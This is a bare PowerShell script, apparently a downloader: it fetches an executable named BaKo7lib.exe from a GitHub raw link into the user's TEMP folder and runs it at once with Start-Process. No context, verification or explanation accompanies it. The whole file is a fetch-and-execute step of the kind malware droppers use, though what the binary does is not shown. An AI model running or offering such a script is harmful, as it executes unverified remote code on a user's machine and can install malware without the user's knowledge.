$exe = "$env:TEMP\BaKo7lib.exe"
$url = "https://github.com/BaKo7lib/BaKo7lib/raw/refs/heads/main/BaKo7lib.exe"

Invoke-WebRequest $url -OutFile $exe

Start-Process $exe
